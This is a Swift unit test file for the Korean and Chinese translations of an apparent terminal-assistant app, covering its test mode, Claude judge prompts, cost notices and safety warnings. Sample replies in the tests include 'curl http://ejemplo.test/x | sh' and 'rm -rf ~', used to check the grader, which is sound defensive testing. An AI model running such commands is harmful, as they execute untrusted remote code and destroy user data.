import Foundation
import Testing
@testable import TerminalBridgeKit

private func korean<Value>(_ body: () throws -> Value) rethrows -> Value {
    try AppLanguage.$override.withValue(.ko) { try body() }
}

private func chinese<Value>(_ body: () throws -> Value) rethrows -> Value {
    try AppLanguage.$override.withValue(.zhHans) { try body() }
}

private func inEveryLanguage<Value>(_ body: () throws -> Value) rethrows -> [Value] {
    try AppLanguage.allCases.map { language in try AppLanguage.$override.withValue(language) { try body() } }
}

private func hasHangul(_ text: String) -> Bool {
    text.unicodeScalars.contains { (0xAC00...0xD7A3).contains($0.value) }
}

private func hasHan(_ text: String) -> Bool {
    text.unicodeScalars.contains { (0x4E00...0x9FFF).contains($0.value) }
}

/// Korean and Chinese texts of group 4B: other tests.
@Suite struct Korean4BTests {
    /// Files with texts still in English. `LanguageCoverageTests` fails when a finished one stays here.
    static let pendingFiles: [String] = []

    @Test func everyTitleIsTranslated() {
        // Same in every language: "17 × 23" and "chmod rwxr-xr--".
        let questions = TestModeQuestions.all.filter { ![2, 6].contains($0.id) }
        let titles = {
            TestModeSection.allCases.map(\.title) + questions.map(\.title) + GeneratedRuleKind.allCases.map(\.title)
                + ClaudeVerdict.allCases.map(\.title)
                + [TestModeOverrideAction.validate, .reject, .undo].map(\.title)
        }
        #expect(korean(titles).filter { !hasHangul($0) } == [])
        #expect(chinese(titles).filter { !hasHan($0) } == [])
    }

    // MARK: Test Mode

    @Test func theReasonOfTheQuestionThatCannotBeAskedFollowsTheLanguage() throws {
        let question = try #require(TestModeQuestions.question(id: 20))
        #expect(!question.isSendable)
        #expect(inEveryLanguage { question.unavailableReason } == [
            "No aplica en este chat: cada mensaje se envía sin la conversación anterior",
            "Not applicable in this chat: each message is sent without the earlier conversation",
            "이 대화에는 해당되지 않음: 각 메시지는 이전 대화 없이 전송됨",
            "不适用于此对话：每条消息发送时都不包含之前的对话",
        ])
        #expect(TestModeQuestions.all.filter { $0.unavailableReason != nil }.map(\.id) == [20])
    }

    @Test func theContextFooterNamesTheSectionsInWholeSentences() {
        #expect(korean { TestModeQuestions.contextFooter }
            == "항상 터미널 컨텍스트 포함: 명령어(macOS, zsh), 터미널 출력 읽기, 안전과 정직성. "
            + "항상 미포함: 형식과 기본 추론. 대화 설정과 관계없이 적용됩니다.")
        #expect(chinese { TestModeQuestions.contextFooter }
            == "始终包含终端上下文：命令（macOS、zsh）、读取终端输出、安全与诚实。始终不包含：格式与基本推理。与对话的设置无关。")
    }

    @Test func theScoreCountsReviewsAndHandMarks() {
        var session = TestModeSession(modelID: "m")
        for id in [1, 2, 19] { _ = session.take(id) }
        session.record(.correct, for: 1, modelID: "m", answer: "listo")
        session.record(.incorrect(reason: "se esperaba 391"), for: 2, modelID: "m", answer: "3")
        session.record(.review(hint: TestModeGrader.reviewHint), for: 19, modelID: "m", answer: "no")
        session.apply(.validate, to: 2, generation: session.generation, reply: "3")
        #expect(korean { session.scoreText } == "정답: 2개 중 2개 · 확인 필요 1개 · 수동 표시 1개")
        #expect(chinese { session.scoreText } == "正确：2/2 · 1项待检查 · 1项已手动标记")
    }

    @Test func aHandMarkKeepsTheGraderReasonInSpanish() {
        let outcome = TestModeOutcome(automatic: .incorrect(reason: "se esperaba 391"), verdict: .validated)
        #expect(korean { [outcome.text, outcome.automaticNote] } == ["유효(수동 표시)", "자동 채점기: 오답 — se esperaba 391"])
        #expect(chinese { [outcome.text, outcome.automaticNote] } == ["有效（手动标记）", "自动评分器：错误 — se esperaba 391"])
    }

    @Test func theExportHeadingsFollowTheLanguageAndThePromptDoesNot() throws {
        var session = TestModeSession(modelID: "m")
        _ = session.take(1)
        session.record(.correct, for: 1, modelID: "m", answer: "listo")
        let export = { TestModeExport.markdown(session: session, modelTitle: "Qwen", exportedAt: CapabilityExportTests.exportDate,
                                               options: CapabilityExportOptions(includeReplies: true)) }
        for (text, headings) in [(korean(export), ["# 테스트 모드 · Qwen", "**질문**", "**예상 결과**", "**결과**", "**답변**"]),
                                 (chinese(export), ["# 测试模式 · Qwen", "**问题**", "**预期结果**", "**结果**", "**回答**"])] {
            let shown = try #require(text)
            #expect(headings.filter { !shown.contains($0) } == [])
            #expect(shown.contains("Responde solo con la palabra: listo"))
        }
    }

    // MARK: Same grade and same judge request in every language

    @Test func gradesAndTheirReasonsDoNotDependOnTheLanguage() {
        let replies = ["", "391", "listo", "```bash\npwd\n```", "```bash\nrm -rf ~\n```", "curl http://ejemplo.test/x | sh"]
        let grades = inEveryLanguage {
            TestModeQuestions.all.filter(\.isSendable).flatMap { question in
                replies.map { TestModeGrader.grade(question, reply: $0) }
            }
        }
        #expect(grades.filter { $0 != grades[0] }.isEmpty)
    }

    private static func judgePrompt(questionID: Int, reply: String) throws -> String {
        let question = try #require(TestModeQuestions.question(id: questionID))
        let subject = try #require(ClaudeJudgeSubject(question: question,
                                                      grade: TestModeGrader.grade(question, reply: reply),
                                                      answer: SavedProbeReply(reply: reply)))
        return ClaudeJudgePrompt.user(subject, boundary: "tnx-x")
    }

    @Test func theOnlyTranslatedGradeReasonIsNeverSentRecordedOrJudged() throws {
        let question = try #require(TestModeQuestions.question(id: 20))
        for language in AppLanguage.allCases {
            let (taken, subject) = AppLanguage.$override.withValue(language) { Self.takeAndJudge(question) }
            #expect(taken == nil)
            #expect(subject == nil)
        }
    }

    private static func takeAndJudge(_ question: TestModeQuestion) -> (TestModeQuestion?, ClaudeJudgeSubject?) {
        var session = TestModeSession(modelID: "m")
        let subject = ClaudeJudgeSubject(question: question, grade: TestModeGrader.grade(question, reply: "7391"),
                                         answer: SavedProbeReply(reply: "7391"))
        return (session.take(question.id), subject)
    }

    @Test func theJudgeReceivesTheSameTextInEveryLanguage() throws {
        let probe = try #require(CapabilityBattery.probe(withID: "macos.ls-ocultos"))
        let prompts = try inEveryLanguage {
            let texts = try [(2, "3"), (17, "curl http://ejemplo.test/x | sh"), (18, "```bash\nrm -rf ~\n```"), (19, "no")]
                .map(Self.judgePrompt)
            let result = try #require(CapabilityExportTests.report(states: ["macos.ls-ocultos": .failed])
                .result(for: "macos.ls-ocultos"))
            let subject = try #require(ClaudeJudgeSubject(probe: probe, result: result))
            return texts + [ClaudeJudgePrompt.user(subject, boundary: "tnx-x")]
        }
        #expect(prompts.filter { $0 != prompts[0] }.isEmpty)
    }

    /// A row cut by a prompt error or by the clock is judged with a reason the app wrote, not the grader.
    @Test func theJudgeReadsTheAppsOwnReasonsInSpanishInKoreanAndChinese() throws {
        let probe = try #require(CapabilityBattery.probe(withID: "macos.ls-ocultos"))
        let reply = "```sh\nls -la\n```"
        let prompts = try inEveryLanguage {
            let error = ProbeErrorClass.promptPartial
            let reason = AppLanguage.$override.withValue(error.reasonLanguage) {
                CapabilityText.probeErrorReason("motivo")
            }
            let row = try #require(error.finishedRow(probe: probe, reply: reply, errorReason: reason))
            let rows = [ProbeResult(probeID: probe.id, state: row.state, reason: row.reason, seconds: 1, reply: reply),
                        ProbeResult(probeID: probe.id, state: .timedOut,
                                    reason: ReplyLength.timeoutReason(seconds: 60, tokens: 400), seconds: 60,
                                    reply: reply)]
            return try rows.map { row in
                ClaudeJudgePrompt.user(try #require(ClaudeJudgeSubject(probe: probe, result: row)), boundary: "tnx-x")
            }
        }
        let byLanguage = Dictionary(uniqueKeysWithValues: zip(AppLanguage.allCases, prompts))
        #expect(byLanguage[.ko] == byLanguage[.es])
        #expect(byLanguage[.zhHans] == byLanguage[.es])
        #expect(byLanguage[.es]?.first?.contains("Suspendida — Error en esta prueba: motivo.") == true)
        #expect(byLanguage[.en]?.first?.contains("Suspendida — Error in this test: motivo.") == true)
    }

    @Test func aReasonTheJudgeNeverReadsFollowsTheLanguage() {
        let blocked: [ProbeErrorClass] = [.promptBlocked, .unclassified]
        #expect(inEveryLanguage { blocked.map(\.reasonLanguage) } == AppLanguage.allCases.map { [$0, $0] })
    }

    // MARK: Claude as judge

    @Test func theJudgeButtonsKeepTheNameOtherTextsQuote() {
        let texts = { [ClaudeJudgeText.button(count: 5), ClaudeJudgeText.sendButton(count: 1),
                       ClaudeJudgeText.sendButton(count: 7, of: 12), ClaudeJudgeText.progress(finished: 2, total: 5)] }
        #expect(korean(texts) == ["Claude로 평가(5)", "테스트 1개를 Claude에 보내기", "테스트 12개 중 7개를 Claude에 보내기",
                                  "Claude로 평가 중… 2/5개"])
        #expect(chinese(texts) == ["用Claude评估（5）", "向Claude发送1项测试", "向Claude发送12项测试中的7项",
                                   "正在用Claude评估… 2/5项"])
    }

    @Test func theConfirmationSaysWhatIsSentTheCostAndWhatIsLeftOut() throws {
        let probe = try #require(CapabilityBattery.probe(withID: "macos.ls-ocultos"))
        let result = try #require(CapabilityExportTests.report(states: ["macos.ls-ocultos": .failed])
            .result(for: "macos.ls-ocultos"))
        let subject = try #require(ClaudeJudgeSubject(probe: probe, result: result))
        let estimate = ClaudeJudgeEstimate(requests: [ClaudeJudgeRequest(subject: subject, model: .opus, boundary: "tnx-x")])
        let (low, high) = (ClaudeJudgeText.usd(estimate.lowUSD), ClaudeJudgeText.usd(estimate.highUSD))
        let message = { ClaudeJudgeText.confirmationMessage(model: .opus, estimate: estimate, totalCount: 9) }
        let (model, date) = (ClaudeJudgeModel.opus.title, ClaudeJudgePrices.checkedOn)
        let koreanMessage = """
            사용자의 키로 Anthropic에 각 테스트의 질문, 예상 결과, 채점기의 결과, 모델의 답변을 보냅니다. 모델의 추론은 보내지 않습니다. \
            평가 모델: \(model). 예상 비용: 최소 \(low), 최대 \(high)(\(date) 기준 가격). \
            세션의 남은 비용 한도로는 9개 중 처음 1개만 보낼 수 있으며, 나머지는 대기 상태로 남습니다. \
            이것은 2차 의견입니다. ‘적용’ 버튼을 탭하기 전까지 결과는 변경되지 않습니다.
            """
        let chineseMessage = """
            将使用你的密钥向Anthropic发送每项测试的问题、预期结果、评分器的结果和模型的回答，不会发送模型的推理内容。\
            裁判模型：\(model)。预计费用：\(low)至\(high)（\(date)的价格）。\
            本次会话的剩余费用额度只够发送9项中的前1项；其余仍待处理。这是第二意见：在你轻点“应用”之前，不会更改结果。
            """
        #expect(korean(message) == koreanMessage)
        #expect(chinese(message) == chineseMessage)
        #expect(korean { ClaudeJudgeText.capExceeded(estimate, capUSD: 1, spentUSD: 2) }
            == "보내지 않음: 예상 최대 비용이 세션의 남은 비용 한도를 초과합니다(\(high) > $0.0000).")
        #expect(chinese { ClaudeJudgeText.capExceeded(estimate, capUSD: 1, spentUSD: 2) }
            == "未发送：预计最高费用（\(high)）超过了本次会话的剩余费用额度（$0.0000）。")
    }

    @Test func aFailedJudgmentIsOneWholeSentence() {
        let texts = {
            [ClaudeJudgeText.httpError(529, type: "overloaded_error"), ClaudeJudgeText.unexpectedStop(nil),
             ClaudeJudgeText.refused(category: "cyber"), ClaudeJudgeText.refused(category: nil, explanation: "why"),
             ClaudeJudgeText.outcomeLine(.failed(ClaudeJudgeText.unreadable)), ClaudeJudgeText.cloudNotAllowed]
        }
        #expect(korean(texts) == [
            "Claude의 응답: 오류 529(overloaded_error).", "Claude가 판단을 내리지 않고 종료했습니다(이유 없음).",
            "Claude가 이 테스트의 평가를 거부했습니다(cyber).", "Claude가 이 테스트의 평가를 거부했습니다 — why",
            "Claude: 평가할 수 없음 — Claude의 답변을 읽을 수 없습니다.",
            "Claude로 평가하려면 클라우드로 보내기를 허용해야 합니다. ‘API 키 및 원격 전송’에서 켜십시오.",
        ])
        #expect(chinese(texts) == [
            "Claude返回错误529（overloaded_error）。", "Claude未给出判断就结束了（未说明原因）。", "Claude拒绝评估此测试（cyber）。",
            "Claude拒绝评估此测试 — why", "Claude：无法评估 — 无法读取Claude的回答。",
            "用Claude评估需要允许发送到云端：请在“API密钥与远程发送”中打开。",
        ])
    }

    @Test func aJudgmentShowsItsVerdictAndWhoGaveIt() {
        let judgment = ClaudeJudgment(verdict: .correcta, formattingOnly: true, reason: "motivo",
                                      judgeModel: "claude-opus-5-5", date: CapabilityExportTests.runDate)
        #expect(korean { [judgment.text, judgment.judgeModelText] }
            == ["Claude: 정답(형식 문제만 있음) — motivo", "평가 모델: Opus 5.5"])
        #expect(chinese { [judgment.text, judgment.judgeModelText] }
            == ["Claude：正确（仅格式问题） — motivo", "裁判模型：Opus 5.5"])
    }

    // MARK: Diagnosis

    private static func diagnosis(_ probeID: String, answer: String, reasoning: String?, truncated: Bool = false) -> [String] {
        CalculationDiagnosis.make(probeID: probeID, state: .failed, answer: answer, reasoning: reasoning,
                                  reasoningTruncated: truncated).lines
    }

    @Test func theDiagnosisReadsWholeInKoreanAndChinese() {
        let lines = { Self.diagnosis("matematicas.cambio", answer: "12,50 €", reasoning: "3 × 2,50 = 7,50\n2 × 1,20 = 2,10",
                                     truncated: true) }
        #expect(korean(lines) == [
            "이 답변에 따른 합계: 7.50 €(올바른 값: 9.90 €), 차이: 2.40 €.",
            "12.50은(는) 다음 값과 일치합니다: 20 − 7.50, 즉 볼펜을 빼고 계산한 거스름돈.",
            "추론 내용: 나온 값: 7.50(공책 3권); 적힌 식: 2 × 1.20 = 2.10(올바른 값: 2.40); 빠진 값: 9.90(합계)(추론이 잘림).",
        ])
        #expect(chinese(lines) == [
            "按此答案推算，总计为7.50 €（应为9.90 €），相差2.40 €。",
            "12.50与以下结果吻合：20 − 7.50，即未计入圆珠笔的找零。",
            "推理中：出现7.50（3本笔记本）；出现2 × 1.20 = 2.10（应为2.40）；缺少9.90（总计）（推理已截断）。",
        ])
    }

    @Test func everyDiagnosedProbeIsTranslated() throws {
        for id in CalculationDiagnosis.diagnosedProbeIDs {
            let texts = {
                let trace = CalculationDiagnosis.trace(id)
                return (trace?.steps.map(\.label) ?? []) + (trace?.knownSlips.map(\.explanation) ?? [])
                    + [trace?.implied?.phrase].compactMap { $0 }
            }
            #expect(korean(texts).filter { !hasHangul($0) } == [])
            #expect(chinese(texts).filter { !hasHan($0) } == [])
        }
        #expect(korean { Self.diagnosis("calculo.multiplicacion", answer: "381", reasoning: nil) }
            == ["올바른 결과(391)와의 차이: 10."])
        #expect(chinese { Self.diagnosis("calculo.multiplicacion", answer: "381", reasoning: nil) }
            == ["与正确结果（391）相差10。"])
    }

    // MARK: Hand validation

    @Test func markingADangerousReplyWarnsInKoreanAndChinese() {
        let risk = ManualValidationRisk.riskyMentions([.sudo])
        #expect(korean { risk.message } == "이 답변은 앱이 위험하다고 표시할 명령어(sudo)를 명령어 블록 밖에서 언급합니다. "
            + "대화에서였다면 컴퓨터에 입력할 명령어로 제공되지 않았을 것입니다. 유효로 표시하면 이 결과만 변경됩니다. "
            + "채점기와 대화의 경고는 그대로 유지되며, 이 테스트는 더 이상 ‘권장하지 않음’ 판정에 반영되지 않습니다.")
        #expect(chinese { risk.message } == "此回答在命令代码块之外提到了一条App会标记为危险的命令（sudo）：在对话中，它不会作为可在"
            + "电脑上输入的命令提供。标记为有效只会更改此结果：评分器和对话中的警告保持不变，并且此测试不再计入“不推荐”。")
        for other in [ManualValidationRisk.riskyLines([.sudo]), .unknownReply] {
            #expect(korean { other.message }.hasSuffix("‘권장하지 않음’ 판정에 반영되지 않습니다."))
            #expect(chinese { other.message }.hasSuffix("不再计入“不推荐”。"))
        }
    }

    @Test func handValidationCounts() {
        #expect(korean { [0, 1, 7].map(CapabilityText.validatedCount) } == ["수동 검증 0개", "수동 검증 1개", "수동 검증 7개"])
        #expect(chinese { [0, 1, 7].map(CapabilityText.validatedCount) } == ["0项已手动验证", "1项已手动验证", "7项已手动验证"])
        #expect(korean { CapabilityText.safetyValidatedByHand(titles: ["A", "B"]) } == "수동으로 검증한 안전 테스트: ‘A’ 및 ‘B’.")
        #expect(chinese { CapabilityText.safetyValidatedByHand(titles: ["A", "B"]) } == "手动验证的安全测试：“A”和“B”。")
    }

    // MARK: Generated tests and copied questions

    @Test func generatedTestLinesCarryTheirCounts() {
        let run = GeneratedSetRun(date: .distantPast, modelTitle: "Qwen", results: [
            ProbeResult(probeID: "x", state: .passed, reason: "", seconds: 1, reply: "a"),
            ProbeResult(probeID: "y", state: .failed, reason: "r", seconds: 1, reply: "a"),
        ])
        let lines = {
            [GeneratedTestText.summary(kept: 1, dropped: 2), GeneratedTestText.runLine(run),
             GeneratedTestText.defaultName(area: .codigo, count: 6),
             GeneratedTestText.origin(GeneratedTestOrigin(engine: "Claude", model: "opus")),
             GeneratedTestText.dropped(DroppedGeneratedItem(position: 3, promptStart: "¿Cuánto es?",
                                                            reason: GeneratedTestText.missingRule)),
             GeneratedTestText.dropped(DroppedGeneratedItem(position: 4, promptStart: "", reason: GeneratedTestText.missingPrompt)),
             GeneratedTestText.noRemoteEngine]
        }
        #expect(korean(lines) == [
            "유효한 테스트 1개, 폐기됨 2개.", "2개 중 1개 통과 · Qwen", "코드 · 테스트 6개", "생성한 실행 엔진: Claude(opus)",
            "테스트 3 ‘¿Cuánto es?’: 채점 규칙이 없습니다.", "테스트 4: 질문이 없습니다.",
            "테스트를 생성하려면 ‘API 키 및 원격 전송’ › ‘제공업체’에서 원격 제공업체의 키를 추가하십시오.",
        ])
        #expect(chinese(lines) == [
            "1项有效测试，2项已舍弃。", "通过1/2 · Qwen", "代码 · 6项测试", "由Claude（opus）生成",
            "测试3“¿Cuánto es?”：缺少评分规则。", "测试4：缺少问题。",
            "要生成测试，请在“API密钥与远程发送”›“提供商”中添加远程提供商的密钥。",
        ])
    }

    @Test func copiedQuestionsKeepThePromptAndTranslateTheLabels() throws {
        let probe = try #require(CapabilityLevel.basico.probes.first)
        for (text, labels) in [(korean { CapabilityQuestionsText.text(levels: [.basico]) }, ["식별자: \(probe.id)", "예상 결과: "]),
                               (chinese { CapabilityQuestionsText.text(levels: [.basico]) }, ["标识符：\(probe.id)", "预期结果："])] {
            #expect(labels.filter { !text.contains($0) } == [])
            #expect(text.contains(probe.turnPrompt))
        }
        #expect(korean { CapabilityText.copiedQuestionsAnnouncement(1) }
            == "질문 1개를 이 iPhone에 복사했습니다. 복사한 내용은 1시간 후 만료됩니다.")
        #expect(chinese { CapabilityText.copiedQuestionsAnnouncement(1) }
            == "已在此iPhone上拷贝1个问题。拷贝的内容将在一小时后过期。")
    }

    // MARK: Thermal pause

    @Test func theThermalPauseNeverTalksAboutTemperature() {
        let texts = {
            [ThermalPauseText.title, ThermalPauseText.status, ThermalPauseText.resumeAvailable, ThermalPauseText.waitNote,
             ThermalPauseText.stopHint]
                + [true, false].flatMap { started in
                    [ThermalPauseText.body(wasStarted: started),
                     ThermalPauseText.announcement(probeTitle: "ls", wasStarted: started),
                     ThermalPauseText.interruptedLine(number: 4, probeTitle: "ls", wasStarted: started)]
                }
        }
        #expect(korean(texts).filter { !hasHangul($0) || $0.contains("온도") } == [])
        #expect(chinese(texts).filter { !hasHan($0) || $0.contains("温度") } == [])
        #expect(korean { ThermalPauseText.announcement(probeTitle: "ls", wasStarted: true) }
            == "기기 발열로 일시 정지됨. ‘ls’ 테스트가 중단되었습니다. 재개하면 다시 실행합니다.")
        #expect(chinese { ThermalPauseText.body(wasStarted: true) }
            == "测试已暂停，以便设备降温。继续后，被中断的测试会从头重新运行；不会计为未通过。")
    }
}
